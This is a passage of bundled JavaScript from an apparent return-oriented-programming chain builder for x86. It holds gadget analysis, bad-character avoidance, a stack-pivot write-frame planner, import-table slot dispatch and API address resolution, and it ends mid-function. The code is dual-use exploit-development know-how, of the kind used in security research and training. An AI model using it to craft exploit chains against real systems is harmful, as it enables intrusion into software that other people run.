  var SUBREGISTER_PARENT2 = {
    ax: "eax",
    al: "eax",
    ah: "eax",
    bx: "ebx",
    bl: "ebx",
    bh: "ebx",
    cx: "ecx",
    cl: "ecx",
    ch: "ecx",
    dx: "edx",
    dl: "edx",
    dh: "edx",
    si: "esi",
    di: "edi",
    bp: "ebp",
    sp: "esp"
  };
  var X86_REGISTERS3 = /* @__PURE__ */ new Set([
    "eax",
    "ebx",
    "ecx",
    "edx",
    "esi",
    "edi",
    "ebp",
    "esp",
    ...Object.keys(SUBREGISTER_PARENT2)
  ]);
  var STACK_UNSAFE_MNEMONICS2 = /* @__PURE__ */ new Set(["push", "pusha", "pushad", "leave", "enter", "call", "jmp", "int", "iret"]);
  function parent(reg) {
    var _a;
    return (_a = SUBREGISTER_PARENT2[reg]) != null ? _a : reg;
  }
  function normalizeRegister2(operand) {
    const reg = operand == null ? void 0 : operand.trim().toLowerCase();
    if (!reg || !X86_REGISTERS3.has(reg)) return void 0;
    return parent(reg);
  }
  function parseImmediate2(operand) {
    if (operand === void 0) return void 0;
    const t = operand.trim().toLowerCase();
    if (/^0x[0-9a-f]+$/.test(t)) return parseInt(t, 16);
    if (/^[0-9]+$/.test(t)) return parseInt(t, 10);
    if (/^[0-9a-f]+h$/.test(t)) return parseInt(t.slice(0, -1), 16);
    return void 0;
  }
  function analyzeGadget(gadget) {
    var _a, _b;
    const popRegs = [];
    const writes2 = /* @__PURE__ */ new Set();
    const espFillers = [];
    const lastWriteWasPop = /* @__PURE__ */ new Map();
    let safe = true;
    const insns = gadget.instructions;
    for (let i = 0; i < insns.length; i++) {
      const insn = insns[i];
      const mnemonic = insn.mnemonic.trim().toLowerCase();
      if (mnemonic === "ret" || mnemonic === "retn") break;
      const rawDst = (_a = insn.operands[0]) == null ? void 0 : _a.trim().toLowerCase();
      const dst = normalizeRegister2(insn.operands[0]);
      if (mnemonic === "pop") {
        const reg = (_b = dst != null ? dst : rawDst) != null ? _b : "?";
        popRegs.push(reg);
        writes2.add(reg);
        lastWriteWasPop.set(reg, true);
        continue;
      }
      if ((mnemonic === "add" || mnemonic === "sub") && rawDst === "esp") {
        const imm = parseImmediate2(insn.operands[1]);
        if (imm === void 0 || imm % 4 !== 0 || mnemonic === "sub") {
          safe = false;
          continue;
        }
        for (let k = 0; k < imm / 4; k++) {
          espFillers.push({ kind: "value", value: 1094795585, comment: `junk (add esp, 0x${imm.toString(16)})` });
        }
        continue;
      }
      if (STACK_UNSAFE_MNEMONICS2.has(mnemonic)) {
        safe = false;
        continue;
      }
      if (dst === "esp") {
        safe = false;
        continue;
      }
      if (mnemonic === "xchg") {
        const a = normalizeRegister2(insn.operands[0]);
        const b = normalizeRegister2(insn.operands[1]);
        if (a === "esp" || b === "esp") {
          safe = false;
          continue;
        }
        if (a) {
          writes2.add(a);
          lastWriteWasPop.set(a, false);
        }
        if (b) {
          writes2.add(b);
          lastWriteWasPop.set(b, false);
        }
        continue;
      }
      if (mnemonic === "cmp" || mnemonic === "test" || mnemonic === "nop") continue;
      if (dst) {
        writes2.add(dst);
        lastWriteWasPop.set(dst, false);
      }
    }
    const cleanPops = /* @__PURE__ */ new Set();
    for (const [reg, wasPop] of lastWriteWasPop) {
      if (wasPop) cleanPops.add(reg);
    }
    return { popRegs, cleanPops, writes: writes2, espFillers, safe };
  }
  function describeGadget(gadget) {
    return gadget.instructions.map((insn) => insn.operands.length > 0 ? `${insn.mnemonic} ${insn.operands.join(", ")}` : insn.mnemonic).join(" ; ");
  }
  function isBadcharFree2(value, badchars) {
    if (badchars.size === 0) return true;
    const w = value >>> 0;
    for (let i = 0; i < 4; i++) {
      if (badchars.has(w >>> i * 8 & 255)) return false;
    }
    return true;
  }
  function addressBadcharFree(address, badchars) {
    return isBadcharFree2(Number(address & BigInt(4294967295)), badchars);
  }
  function planRegisterSetupPacking(index, targets, badchars = [], preferStable) {
    const prevHint = getStableAddressHint();
    setStableAddressHint(preferStable != null ? preferStable : prevHint);
    try {
      return planRegisterSetupPackingInner(index, targets, badchars);
    } finally {
      setStableAddressHint(prevHint);
    }
  }
  function planRegisterSetupPackingInner(index, targets, badchars = []) {
    var _a, _b;
    const bc = new Set(badchars.map((b) => b & 255));
    const targetValues = /* @__PURE__ */ new Map();
    for (const [reg, value] of Object.entries(targets)) {
      targetValues.set(parent(reg.trim().toLowerCase()), value >>> 0);
    }
    const workingIndex = bc.size === 0 ? index : buildCapabilities(index.gadgets.filter((g) => {
      const addr = firstKnownAddress(g);
      return addr === void 0 || addressBadcharFree(addr, bc);
    }));
    const MAX_RET_IMM2 = 64;
    const candidates2 = workingIndex.gadgets.map((gadget) => ({ gadget, shape: analyzeGadget(gadget), address: firstKnownAddress(gadget), retImm: retImmBytes(gadget) })).filter((c) => c.address !== void 0 && c.retImm >= 0 && c.retImm <= MAX_RET_IMM2 && c.shape.safe && c.shape.popRegs.length > 0).map((c) => ({ gadget: c.gadget, shape: c.shape, address: c.address, retImm: c.retImm, score: c.gadget.score }));
    const clobberFrequency = /* @__PURE__ */ new Map();
    for (const c of candidates2) {
      for (const reg of c.shape.writes) clobberFrequency.set(reg, ((_a = clobberFrequency.get(reg)) != null ? _a : 0) + 1);
    }
    const pending = new Set(targetValues.keys());
    const done = /* @__PURE__ */ new Set();
    const steps = [];
    const ordered = [];
    const keyGreater = (a, b) => {
      if (!b) return true;
      for (let i = 0; i < a.length; i++) {
        if (a[i] !== b[i]) return a[i] > b[i];
      }
      return false;
    };
    while (pending.size > 0) {
      let best;
      let bestKey;
      for (const candidate of candidates2) {
        if (!addressBadcharFree(candidate.address, bc)) continue;
        let corrupts = false;
        for (const reg of candidate.shape.writes) {
          if (done.has(reg)) {
            corrupts = true;
            break;
          }
        }
        if (corrupts) continue;
        const cover = /* @__PURE__ */ new Set();
        for (const reg of candidate.shape.cleanPops) {
          if (!pending.has(reg)) continue;
          if (!isBadcharFree2(targetValues.get(reg), bc)) continue;
          cover.add(reg);
        }
        if (cover.size === 0) continue;
        const waste = candidate.shape.writes.size - cover.size + candidate.shape.espFillers.length;
        let deferSum = 0;
        for (const reg of cover) deferSum += (_b = clobberFrequency.get(reg)) != null ? _b : 0;
        const stable = isAddressStable(candidate.address) ? 1 : 0;
        const key2 = [stable, cover.size, -deferSum, -waste, candidate.score, -candidate.retImm];
        if (keyGreater(key2, bestKey)) {
          bestKey = key2;
          best = { candidate, cover };
        }
      }
      if (best) {
        const { candidate, cover } = best;
        steps.push({ kind: "gadget", address: candidate.address, comment: describeGadget(candidate.gadget) });
        const lastIndexOf = /* @__PURE__ */ new Map();
        candidate.shape.popRegs.forEach((reg, idx) => lastIndexOf.set(reg, idx));
        candidate.shape.popRegs.forEach((reg, idx) => {
          if (cover.has(reg) && lastIndexOf.get(reg) === idx) {
            steps.push({ kind: "value", value: targetValues.get(reg) >>> 0, comment: `${reg} = ${hex32(targetValues.get(reg))}` });
          } else {
            steps.push({ kind: "value", value: 1094795585, comment: `junk (${reg})` });
          }
        });
        steps.push(...candidate.shape.espFillers);
        steps.push(...retImmPadding(candidate.retImm));
        for (const reg of cover) {
          pending.delete(reg);
          done.add(reg);
          ordered.push(reg);
        }
        continue;
      }
      const arith = pickArithmeticBuild(workingIndex, pending, targetValues, badchars, done, keyGreater);
      if (!arith) break;
      steps.push(...arith.recipe.steps);
      pending.delete(arith.register);
      done.add(arith.register);
      ordered.push(arith.register);
    }
    const unresolved = [...pending].map((reg) => ({ register: reg, reason: reasonFor(reg, workingIndex, candidates2, done, targetValues, badchars, bc) }));
    const finalSteps = fixRetImmPadding(steps);
    return { steps: finalSteps, ordered, unresolved, stackBytes: finalSteps.length * 4, success: unresolved.length === 0 };
  }
  function pickArithmeticBuild(index, pending, targetValues, badchars, done, keyGreater) {
    const preserve = [...done];
    let best;
    let bestKey;
    for (const reg of pending) {
      const recipe = solveValue(index, reg, targetValues.get(reg), badchars, preserve);
      if (!recipe) continue;
      const scratchIsPendingTarget = recipe.scratchRegister && pending.has(recipe.scratchRegister) ? 1 : 0;
      const usesScratch = recipe.scratchRegister ? 1 : 0;
      const key2 = [scratchIsPendingTarget, usesScratch, -recipe.stackBytes];
      if (keyGreater(key2, bestKey)) {
        bestKey = key2;
        best = { register: reg, recipe };
      }
    }
    return best;
  }
  function reasonFor(reg, index, candidates2, done, targetValues, badcharList, badchars) {
    const buildableSomehow = solveValue(index, reg, targetValues.get(reg), badcharList) !== void 0;
    const buildablePreserving = solveValue(index, reg, targetValues.get(reg), badcharList, [...done]) !== void 0;
    if (buildableSomehow && !buildablePreserving) {
      return `can only be built using a register already finalized (${[...done].join(", ")}) as scratch; too many registers were set before it \u2014 free a scratch register or build ${reg} earlier`;
    }
    if (!buildableSomehow) {
      return `no pop/arithmetic construction found for ${hex32(targetValues.get(reg))} under these badchars and gadgets`;
    }
    const setters = candidates2.filter((c) => c.shape.cleanPops.has(reg));
    if (setters.length === 0) return `no safe gadget cleanly pops ${reg}`;
    if (!isBadcharFree2(targetValues.get(reg), badchars)) {
      return `value ${hex32(targetValues.get(reg))} contains badchars; build it with rop.construct("${reg}", ...) and set it separately`;
    }
    const blockers = /* @__PURE__ */ new Set();
    for (const setter of setters) {
      for (const w of setter.shape.writes) {
        if (w !== reg && done.has(w)) blockers.add(w);
      }
    }
    if (blockers.size > 0) {
      return `every gadget that sets ${reg} also writes already-finalized ${[...blockers].join(", ")}; no ordering avoids the clobber`;
    }
    return `no gadget sets ${reg} without a badchar in its address`;
  }

  // src/rop/frame_write.ts
  function lastIsRet(g) {
    const last = g.instructions[g.instructions.length - 1];
    return (last == null ? void 0 : last.mnemonic) === "ret";
  }
  function op(g, i, n) {
    var _a, _b;
    return ((_b = (_a = g.instructions[i]) == null ? void 0 : _a.operands[n]) != null ? _b : "").trim().toLowerCase();
  }
  function isBadcharFree3(value, badchars) {
    if (badchars.size === 0) return true;
    const w = value >>> 0;
    for (let i = 0; i < 4; i++) if (badchars.has(w >>> i * 8 & 255)) return false;
    return true;
  }
  function pickBest(cands) {
    return [...cands].filter((g) => firstKnownAddress(g) !== void 0 && retImmBytes(g) >= 0).sort((a, b) => {
      const sa = isAddressStable(firstKnownAddress(a)) ? 0 : 1;
      const sb = isAddressStable(firstKnownAddress(b)) ? 0 : 1;
      if (sa !== sb) return sa - sb;
      if (a.instructions.length !== b.instructions.length) return a.instructions.length - b.instructions.length;
      if (retImmBytes(a) !== retImmBytes(b)) return retImmBytes(a) - retImmBytes(b);
      return b.score - a.score;
    })[0];
  }
  var VALUE_REGS = ["ecx", "edx", "ebx", "esi", "edi", "ebp"];
  function findStores(index) {
    var _a;
    const byReg = /* @__PURE__ */ new Map();
    for (const g of index.gadgets) {
      if (g.instructions.length !== 2 || g.instructions[0].mnemonic !== "mov" || !lastIsRet(g)) continue;
      if (!/\[eax\]$/.test(op(g, 0, 0))) continue;
      const reg = op(g, 0, 1);
      if (!VALUE_REGS.includes(reg)) continue;
      ((_a = byReg.get(reg)) != null ? _a : byReg.set(reg, []).get(reg)).push(g);
    }
    const stores = [];
    for (const [reg, gadgets] of byReg) {
      const best = pickBest(gadgets);
      if (best) stores.push({ gadget: best, reg });
    }
    return stores;
  }
  function findAdvance(index) {
    const cands = index.gadgets.filter((g) => {
      if (!lastIsRet(g)) return false;
      if (g.instructions[0].mnemonic !== "add") return false;
      if (op(g, 0, 0) !== "eax") return false;
      const imm = op(g, 0, 1);
      return imm === "0x4" || imm === "4";
    });
    const gadget = pickBest(cands);
    if (!gadget) return void 0;
    let junkPops = 0;
    for (let i = 1; i < gadget.instructions.length - 1; i++) {
      if (gadget.instructions[i].mnemonic === "pop") junkPops++;
    }
    return { gadget, junkPops };
  }
  function findPivot(index) {
    var _a;
    const xchg = index.gadgets.filter((g) => g.instructions.length === 2 && g.instructions[0].mnemonic === "xchg" && lastIsRet(g) && (op(g, 0, 0) === "eax" && op(g, 0, 1) === "esp" || op(g, 0, 0) === "esp" && op(g, 0, 1) === "eax"));
    const movEsp = index.gadgets.filter((g) => {
      var _a2;
      return ((_a2 = g.instructions[0]) == null ? void 0 : _a2.mnemonic) === "mov" && op(g, 0, 0) === "esp" && op(g, 0, 1) === "eax" && lastIsRet(g);
    });
    return (_a = pickBest(xchg)) != null ? _a : pickBest(movEsp);
  }
  function findCleanPop(index, reg) {
    return pickBest(index.gadgets.filter((g) => g.instructions.length === 2 && g.instructions[0].mnemonic === "pop" && op(g, 0, 0) === reg && lastIsRet(g)));
  }
  function findMemLoads(index, valRegs) {
    const out = [];
    for (const g of index.gadgets) {
      if (g.instructions.length !== 2 || g.instructions[0].mnemonic !== "mov" || !lastIsRet(g)) continue;
      const dst = op(g, 0, 0);
      if (!valRegs.includes(dst) || dst === "eax") continue;
      const m = /\[(eax|ebx|ecx|edx|esi|edi|ebp)\]$/.exec(op(g, 0, 1));
      if (!m || m[1] === "eax") continue;
      out.push({ gadget: g, valReg: dst, ptrReg: m[1] });
    }
    return out.sort((a, b) => (isAddressStable(firstKnownAddress(a.gadget)) ? 0 : 1) - (isAddressStable(firstKnownAddress(b.gadget)) ? 0 : 1));
  }
  function gadgetStep2(g, comment) {
    return { kind: "gadget", address: firstKnownAddress(g), comment };
  }
  function planWriteFrame(index, bufAddress, words2, badchars = [], preferStable) {
    const prevHint = getStableAddressHint();
    setStableAddressHint(preferStable != null ? preferStable : prevHint);
    try {
      return planWriteFrameInner(index, bufAddress, words2, badchars);
    } finally {
      setStableAddressHint(prevHint);
    }
  }
  function planWriteFrameInner(index, bufAddress, words2, badchars) {
    var _a, _b, _c;
    const bc = new Set(badchars.map((b) => b & 255));
    const unsatisfied = [];
    const placeholders = /* @__PURE__ */ new Set();
    const stores = findStores(index);
    const advance = findAdvance(index);
    const pivot = findPivot(index);
    const popEax = findCleanPop(index, "eax");
    const popByReg = /* @__PURE__ */ new Map();
    const popFor = (reg) => {
      if (!popByReg.has(reg)) popByReg.set(reg, findCleanPop(index, reg));
      return popByReg.get(reg);
    };
    if (stores.length === 0) unsatisfied.push("no `mov [eax], <reg> ; ret` store gadget");
    if (!popEax) unsatisfied.push("no clean `pop eax ; ret`");
    if (words2.length > 1 && !advance) unsatisfied.push("no `add eax, 4 ; ret` pointer-advance gadget");
    if (!pivot) unsatisfied.push("no `xchg eax, esp` / `mov esp, eax` pivot gadget");
    if (unsatisfied.length > 0) {
      return { steps: [], unsatisfied, gadgets: {}, placeholders: [], stackBytes: 0, success: false };
    }
    const valRegs = stores.map((s) => s.reg);
    const memLoads = findMemLoads(index, valRegs);
    const resolved = [];
    for (const word of words2) {
      if (word.derefSlot !== void 0) {
        let done = false;
        for (const load of memLoads) {
          const store = stores.find((s) => s.reg === load.valReg);
          if (!store) continue;
          const ptrPop = isBadcharFree3(word.derefSlot, bc) ? popFor(load.ptrReg) : void 0;
          const ptrRecipe = ptrPop ? void 0 : (_a = solveValue(index, load.ptrReg, word.derefSlot, badchars, ["eax"])) != null ? _a : void 0;
          if (!ptrPop && !ptrRecipe) continue;
          resolved.push({ word, store, reg: load.valReg, deref: { memLoad: load.gadget, ptrReg: load.ptrReg, ptrPop, ptrRecipe, slot: word.derefSlot } });
          done = true;
          break;
        }
        if (!done) unsatisfied.push(`no \`mov <valreg>, [ptr] ; ret\` + settable pointer to deref ${hex(word.derefSlot)} for ${word.comment}`);
      } else if (word.placeholder || word.value !== void 0 && isBadcharFree3(word.value, bc)) {
        const store = stores.find((s) => popFor(s.reg) !== void 0);
        if (!store) {
          unsatisfied.push(`no store+pop for ${word.comment}`);
          continue;
        }
        resolved.push({ word, store, reg: store.reg, pop: popFor(store.reg) });
      } else {
        let done = false;
        for (const store of stores) {
          const recipe = solveValue(index, store.reg, word.value, badchars, ["eax"]);
          if (recipe) {
            resolved.push({ word, store, reg: store.reg, recipe });
            done = true;
            break;
          }
        }
        if (!done) unsatisfied.push(`cannot build any of [${stores.map((s) => s.reg).join(", ")}] = ${hex(word.value)} for ${word.comment} while preserving eax`);
      }
    }
    if (unsatisfied.length > 0) {
      return { steps: [], unsatisfied, gadgets: {}, placeholders: [], stackBytes: 0, success: false };
    }
    const steps = [];
    const setEax = (word, comment) => {
      steps.push(gadgetStep2(popEax, "pop eax"));
      if (word.placeholder) {
        placeholders.add(word.placeholder);
        steps.push({ kind: "value", placeholder: word.placeholder, comment });
      } else {
        steps.push({ kind: "value", value: word.value >>> 0, comment });
      }
      steps.push(...retImmPadding(retImmBytes(popEax)));
    };
    setEax(bufAddress, `eax = BUF ${(_b = bufAddress.placeholder) != null ? _b : hex(bufAddress.value)}`);
    resolved.forEach((r, i) => {
      if (i > 0) {
        steps.push(gadgetStep2(advance.gadget, `add eax, 4 -> BUF+0x${(i * 4).toString(16)}`));
        for (let k = 0; k < advance.junkPops; k++) {
          steps.push({ kind: "value", value: 1094795585, comment: "junk (advance side-effect pop)" });
        }
        steps.push(...retImmPadding(retImmBytes(advance.gadget)));
      }
      if (r.deref) {
        if (r.deref.ptrPop) {
          steps.push(gadgetStep2(r.deref.ptrPop, `pop ${r.deref.ptrReg}`));
          steps.push({ kind: "value", value: r.deref.slot >>> 0, comment: `${r.deref.ptrReg} = ${hex(r.deref.slot)} (IAT slot of ${r.word.comment})` });
          steps.push(...retImmPadding(retImmBytes(r.deref.ptrPop)));
        } else {
          steps.push(...r.deref.ptrRecipe.steps);
        }
        steps.push(gadgetStep2(r.deref.memLoad, `mov ${r.reg}, [${r.deref.ptrReg}]  -> ${r.reg} = *${hex(r.deref.slot)} (${r.word.comment})`));
        steps.push(...retImmPadding(retImmBytes(r.deref.memLoad)));
      } else if (r.recipe) {
        steps.push(...r.recipe.steps);
      } else {
        steps.push(gadgetStep2(r.pop, `pop ${r.reg}`));
        if (r.word.placeholder) {
          placeholders.add(r.word.placeholder);
          steps.push({ kind: "value", placeholder: r.word.placeholder, comment: `${r.reg} = ${r.word.placeholder} (${r.word.comment})` });
        } else {
          steps.push({ kind: "value", value: r.word.value >>> 0, comment: `${r.reg} = ${hex(r.word.value)} (${r.word.comment})` });
        }
        steps.push(...retImmPadding(retImmBytes(r.pop)));
      }
      steps.push(gadgetStep2(r.store.gadget, `mov [eax], ${r.reg}  -> BUF+0x${(i * 4).toString(16)} = ${r.word.comment}`));
      steps.push(...retImmPadding(retImmBytes(r.store.gadget)));
    });
    setEax(bufAddress, `eax = BUF ${(_c = bufAddress.placeholder) != null ? _c : hex(bufAddress.value)} (for pivot)`);
    steps.push(gadgetStep2(pivot, "xchg eax, esp  -> ESP = BUF; ret dispatches into BUF[0]"));
    steps.push(...retImmPadding(retImmBytes(pivot)));
    return {
      steps: fixRetImmPadding(steps),
      unsatisfied,
      gadgets: {
        store: firstKnownAddress(resolved[0].store.gadget),
        advance: advance ? firstKnownAddress(advance.gadget) : void 0,
        pivot: firstKnownAddress(pivot),
        popEax: firstKnownAddress(popEax)
      },
      placeholders: [...placeholders],
      stackBytes: steps.length * 4,
      success: true
    };
  }
  function hex(value) {
    return `0x${(value >>> 0).toString(16).toUpperCase().padStart(8, "0")}`;
  }

  // src/rop/slot_dispatch.ts
  var REGS = ["eax", "ebx", "ecx", "edx", "esi", "edi", "ebp"];
  function op2(g, i, n) {
    var _a, _b;
    return ((_b = (_a = g.instructions[i]) == null ? void 0 : _a.operands[n]) != null ? _b : "").trim().toLowerCase();
  }
  function lastIsRet2(g) {
    var _a;
    return ((_a = g.instructions[g.instructions.length - 1]) == null ? void 0 : _a.mnemonic) === "ret";
  }
  function pickBest2(cands) {
    return [...cands].filter((g) => firstKnownAddress(g) !== void 0).sort((a, b) => {
      const sa = isAddressStable(firstKnownAddress(a)) ? 0 : 1;
      const sb = isAddressStable(firstKnownAddress(b)) ? 0 : 1;
      if (sa !== sb) return sa - sb;
      if (a.instructions.length !== b.instructions.length) return a.instructions.length - b.instructions.length;
      if (retImmBytes(a) !== retImmBytes(b)) return retImmBytes(a) - retImmBytes(b);
      return b.score - a.score;
    })[0];
  }
  function findPop(index, reg) {
    return pickBest2(index.gadgets.filter((g) => g.instructions.length === 2 && g.instructions[0].mnemonic === "pop" && op2(g, 0, 0) === reg && lastIsRet2(g)));
  }
  function findMemLoad(index, valReg, ptrReg) {
    return pickBest2(index.gadgets.filter((g) => g.instructions.length === 2 && g.instructions[0].mnemonic === "mov" && lastIsRet2(g) && op2(g, 0, 0) === valReg && new RegExp(`\\[${ptrReg}\\]$`).test(op2(g, 0, 1))));
  }
  function findJmp(index, reg) {
    return pickBest2(index.gadgets.filter((g) => {
      var _a;
      return ((_a = g.instructions[0]) == null ? void 0 : _a.mnemonic) === "jmp" && op2(g, 0, 0) === reg;
    }));
  }
  function stableCount(chain) {
    return [chain.popPtr, chain.deref, chain.dispatch].filter((g) => isAddressStable(firstKnownAddress(g))).length;
  }
  function findDerefChain(index) {
    const candidates2 = [];
    for (const valReg of REGS) {
      const dispatch = findJmp(index, valReg);
      if (!dispatch) continue;
      for (const ptrReg of REGS) {
        const deref = findMemLoad(index, valReg, ptrReg);
        const popPtr = findPop(index, ptrReg);
        if (deref && popPtr) candidates2.push({ popPtr, deref, dispatch, ptrReg, valReg });
      }
    }
    if (candidates2.length === 0) return void 0;
    return candidates2.sort((a, b) => {
      if (stableCount(a) !== stableCount(b)) return stableCount(b) - stableCount(a);
      const selfA = a.ptrReg === a.valReg ? 0 : 1;
      const selfB = b.ptrReg === b.valReg ? 0 : 1;
      if (selfA !== selfB) return selfA - selfB;
      const insA = a.popPtr.instructions.length + a.deref.instructions.length + a.dispatch.instructions.length;
      const insB = b.popPtr.instructions.length + b.deref.instructions.length + b.dispatch.instructions.length;
      if (insA !== insB) return insA - insB;
      return b.popPtr.score + b.deref.score + b.dispatch.score - (a.popPtr.score + a.deref.score + a.dispatch.score);
    })[0];
  }
  function missingDerefParts(index) {
    const missing = [];
    const anyJmp = REGS.some((r) => findJmp(index, r));
    const anyLoad = REGS.some((v) => REGS.some((p) => findMemLoad(index, v, p)));
    if (!anyLoad) missing.push("no `mov <reg>, [<reg>] ; ret` to dereference the IAT slot");
    if (!anyJmp) missing.push("no `jmp <reg>` to dispatch the dereferenced pointer");
    if (anyLoad && anyJmp) {
      missing.push("no register composes pop <ptr> + mov <val>,[<ptr>] + jmp <val> (deref/dispatch registers do not line up)");
    }
    return missing;
  }
  var FAIL = (unsatisfied) => ({
    steps: [],
    unsatisfied,
    gadgets: {},
    placeholders: [],
    stackBytes: 0,
    success: false,
    dispatch: { slot: 0, unstable: [] }
  });
  function planSlotDispatch(index, bufAddress, slot, frame, badchars = [], preferStable, entrySkewBytes = 0) {
    const prevHint = getStableAddressHint();
    setStableAddressHint(preferStable != null ? preferStable : prevHint);
    try {
      const plan = planSlotDispatchInner(index, bufAddress, slot, frame, badchars, preferStable);
      if (plan.success && entrySkewBytes > 0 && plan.steps.length > 0) {
        const fillers = Math.floor(entrySkewBytes / 4);
        const fillerSteps = Array.from({ length: fillers }, () => ({
          kind: "value",
          value: 1111638594,
          comment: `entry-skew filler (vuln ret ${entrySkewBytes} compensation)`
        }));
        plan.steps = [plan.steps[0], ...fillerSteps, ...plan.steps.slice(1)];
        plan.stackBytes = plan.steps.length * 4;
      }
      return plan;
    } finally {
      setStableAddressHint(prevHint);
    }
  }
  function planSlotDispatchInner(index, bufAddress, slot, frame, badchars, preferStable) {
    const chain = findDerefChain(index);
    const missing = [];
    if (!chain) missing.push(...missingDerefParts(index));
    if (frame.length === 0) missing.push("no frame words (need at least a return target)");
    if (!chain || missing.length > 0) return FAIL(missing);
    const popAddr = firstKnownAddress(chain.popPtr);
    const derefAddr = firstKnownAddress(chain.deref);
    const jmpAddr = firstKnownAddress(chain.dispatch);
    const unstable = [];
    if (!isAddressStable(popAddr)) unstable.push(`pop ${chain.ptrReg} @ ${hex2(Number(popAddr))}`);
    if (!isAddressStable(derefAddr)) unstable.push(`mov ${chain.valReg},[${chain.ptrReg}] @ ${hex2(Number(derefAddr))}`);
    if (!isAddressStable(jmpAddr)) unstable.push(`jmp ${chain.valReg} @ ${hex2(Number(jmpAddr))}`);
    const words2 = [
      { value: Number(popAddr) >>> 0, comment: `pop ${chain.ptrReg} ; ret (deref preamble)` },
      { value: slot >>> 0, comment: `IAT slot ${hex2(slot)}` },
      { value: Number(derefAddr) >>> 0, comment: `mov ${chain.valReg},[${chain.ptrReg}] ; ret (deref -> live API)` },
      { value: Number(jmpAddr) >>> 0, comment: `jmp ${chain.valReg} (dispatch)` },
      ...frame
    ];
    const plan = planWriteFrame(index, bufAddress, words2, badchars, preferStable);
    return __spreadProps(__spreadValues({}, plan), {
      dispatch: {
        popPtr: popAddr,
        deref: derefAddr,
        jmp: jmpAddr,
        ptrReg: chain.ptrReg,
        valReg: chain.valReg,
        slot: slot >>> 0,
        unstable
      }
    });
  }
  function hex2(value) {
    return `0x${(value >>> 0).toString(16).toUpperCase().padStart(8, "0")}`;
  }

  // src/rop/api_plan.ts
  function dwordIsByteSafe(value, badchars) {
    const bad = new Set(badchars.map((byte) => byte & 255));
    const word = Number(value & BigInt(4294967295)) >>> 0;
    for (let shift = 0; shift < 32; shift += 8) {
      if (bad.has(word >>> shift & 255)) return false;
    }
    return true;
  }
  function sameModule(left, right) {
    const normalize = (name) => name.toLowerCase().replace(/\.dll$/, "");
    return left !== void 0 && normalize(left) === normalize(right);
  }
  function planApiResolution(target, imports, badchars = []) {
    const candidates2 = [];
    for (const entry of imports) {
      const pointerResolved = entry.pointer !== BigInt(0);
      const targetModuleVerified = sameModule(entry.actualModule, target.module) && entry.actualModuleBase !== void 0;
      const exactExport = entry.pointer === target.address;
      const slotPayloadSafe = dwordIsByteSafe(entry.slot, badchars);
      const base = {
        target,
        ownerModule: entry.ownerModule,
        ownerBase: entry.ownerBase,
        ownerImageBase: entry.ownerImageBase,
        slot: entry.slot,
        pointer: entry.pointer,
        slotPayloadSafe,
        pointerResolved,
        targetModuleVerified
      };
      if (entry.importedSymbol.toLowerCase() === target.symbol.toLowerCase()) {
        const exportRvaVerified = targetModuleVerified && exactExport;
        candidates2.push(__spreadProps(__spreadValues({}, base), {
          strategy: "direct-slot",
          state: exportRvaVerified && slotPayloadSafe ? "ENCODABLE" : exportRvaVerified ? "ADDRESS_VALIDATED" : "DISCOVERED",
          exportRvaVerified,
          recommendation: slotPayloadSafe ? "Use rop.slot_call subject to corpus feasibility." : "Direct slot is validated but cannot be embedded; requires address construction."
        }));
        continue;
      }
      const anchorExact = entry.nearestOffset === BigInt(0) && !!entry.nearestSymbol;
      if (!targetModuleVerified || !anchorExact || !pointerResolved) continue;
      const delta = target.address - entry.pointer & BigInt(4294967295);
      candidates2.push(__spreadProps(__spreadValues({}, base), {
        strategy: "derived-address",
        state: slotPayloadSafe ? "ENCODABLE" : "ADDRESS_VALIDATED",
        exportRvaVerified: true,
        anchor: { symbol: entry.nearestSymbol, pointer: entry.pointer, delta },
        recommendation: slotPayloadSafe ? "Candidate for gadget feasibility analysis; no chain has been constructed." : "Anchor is validated but its slot requires address construction before gadget feasibility analysis."
      }));
    }
    return candidates2.sort((left, right) => {
      const strategy = left.strategy === right.strategy ? 0 : left.strategy === "direct-slot" ? -1 : 1;
      if (strategy !== 0) return strategy;
      if (left.slotPayloadSafe !== right.slotPayloadSafe) return left.slotPayloadSafe ? -1 : 1;
      return Number(left.slot - right.slot);
    });
  }

  // src/rop/api_build.ts
  function op3(gadget, instruction, operand) {
    var _a, _b;
    return ((_b = (_a = gadget.instructions[instruction]) == null ? void 0 : _a.operands[operand]) != null ? _b : "").trim().toLowerCase();
  }
  function isRetTerminated(gadget) {
    return retImmBytes(gadget) >= 0 && firstKnownAddress(gadget) !== void 0;
  }
  function writes(gadget) {
    const result3 = /* @__PURE__ */ new Set();
    for (const instruction of gadget.instructions) {
      const mnemonic = instruction.mnemonic.toLowerCase();
      const destination = op3(gadget, gadget.instructions.indexOf(instruction), 0);
      if (["pop", "mov", "add", "sub", "adc", "sbb", "xor", "or", "and", "not", "neg", "inc", "dec", "xchg"].includes(mnemonic) && /^[a-z]{2,3}$/.test(destination)) result3.add(destination);
      if (mnemonic === "xchg" && /^[a-z]{2,3}$/.test(op3(gadget, gadget.instructions.indexOf(instruction), 1))) {
        result3.add(op3(gadget, gadget.instructions.indexOf(instruction), 1));
      }
    }
    return [...result3];
  }
  function pick(index, predicate, preserve, output) {
    return index.gadgets.filter((gadget) => isRetTerminated(gadget) && predicate(gadget)).filter((gadget) => writes(gadget).every((reg) => reg === output || !preserve.has(reg))).sort((left, right) => retImmBytes(left) - retImmBytes(right) || left.instructions.length - right.instructions.length || right.score - left.score)[0];
  }
  function pickPop(index, register2, preserve, output) {
    return pick(index, (gadget) => gadget.instructions.length === 2 && gadget.instructions[0].mnemonic === "pop" && op3(gadget, 0, 0) === register2, preserve, output);
  }
  function pickLoad(index, output, preserve) {
    return pick(index, (gadget) => gadget.instructions.length === 2 && gadget.instructions[0].mnemonic === "mov" && op3(gadget, 0, 0) === output && op3(gadget, 0, 1) === `[${output}]`, preserve, output);
  }
  function pickAdd(index, output, source, preserve) {
    return pick(index, (gadget) => gadget.instructions.length >= 2 && gadget.instructions[0].mnemonic === "add" && op3(gadget, 0, 0) === output && op3(gadget, 0, 1) === source, preserve, output);
  }
  function addends(delta, badchars) {
    const word = Number(delta & BigInt(4294967295)) >>> 0;
    if (dwordIsByteSafe(BigInt(word), badchars)) return [word];
    for (let byte = 1; byte < 256; byte += 1) {
      const component = (byte << 24 | byte << 16 | byte << 8 | byte) >>> 0;
      const second = word - component >>> 0;
      if (dwordIsByteSafe(BigInt(component), badchars) && dwordIsByteSafe(BigInt(second), badchars)) return [component, second];
    }
    return void 0;
  }
  function buildApiResolution(index, candidate, options = {}) {
    var _a, _b, _c, _d;
    const output = ((_a = options.output) != null ? _a : "eax").toLowerCase();
